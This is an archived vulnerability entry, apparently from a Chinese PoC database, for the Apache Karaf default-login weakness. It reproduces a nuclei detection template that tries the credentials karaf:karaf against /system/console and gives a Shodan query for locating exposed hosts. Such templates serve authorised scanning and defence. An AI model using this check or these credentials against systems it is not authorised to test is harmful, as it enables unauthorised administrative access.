---
title: 'karaf-default-login: Apache Karaf - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Karaf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/karaf-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hpC3PcFJcMemceWbnLCoYp-JLXz73bcsMqkTjqWsK3_XsJ4JGsn1nNpREnlF_lSv1eCyhHSFXwqal_gGrjK7yg
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/karaf_default_login/
- https://karaf.apache.org/manual/latest/security
- https://karaf.apache.org/manual/latest-2.x/users-guide/security.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/karaf-default-login.yaml
- https://visionspace.com/exploiting-the-apache-karaf-console/
- https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/karaf_login/
- https://karaf.apache.org/manual/latest/webconsole
- https://docs.redhat.com/en/documentation/red_hat_fuse/7.7/html-single/apache_karaf_security_guide/index
- https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/apache_karaf_command_execution/
- https://stackoverflow.com/questions/38176918/how-to-secure-the-default-apache-karaf-installation
---

# karaf-default-login: Apache Karaf - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hpC3PcFJcMemceWbnLCoYp-JLXz73bcsMqkTjqWsK3_XsJ4JGsn1nNpREnlF_lSv1eCyhHSFXwqal_gGrjK7yg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Karaf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Karaf contains a default login vulnerability. Default login credentials were detected. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.shodan: realm="karaf"fofa: apache-karaf

## PoC

```yaml
id: karaf-default-login

info:
  name: Apache Karaf - Default Login
  author: s0obi
  severity: high
  description: Apache Karaf contains a default login vulnerability. Default login credentials were detected. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://karaf.apache.org/manual/latest/webconsole
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:karaf:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: realm="karaf"
    product: karaf
    vendor: apache
  tags: default-login,apache,karaf,vuln

http:
  - raw:
      - |
        GET /system/console HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64('karaf:karaf')}}

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Apache Karaf Web Console - Bundles"
          - "Web Console</a>"
          - "Log out</a>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206bc622e5c23aaefb4e26d1a67ecb83d3169c38da8a4ff8389c59af1f5b97a209022100ae320667220cbac352e3d82e89bf4fb6b82893f3428618f815e5b937bea76f82:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_karaf-default-login-apache-karaf-default-login.yaml`](../../pocs/2025/2025_karaf-default-login-apache-karaf-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/karaf-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/karaf_default_login/
- https://karaf.apache.org/manual/latest/security
- https://karaf.apache.org/manual/latest-2.x/users-guide/security.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/karaf-default-login.yaml
- https://visionspace.com/exploiting-the-apache-karaf-console/
- https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/karaf_login/
- https://karaf.apache.org/manual/latest/webconsole
- https://docs.redhat.com/en/documentation/red_hat_fuse/7.7/html-single/apache_karaf_security_guide/index
- https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/apache_karaf_command_execution/
- https://stackoverflow.com/questions/38176918/how-to-secure-the-default-apache-karaf-installation
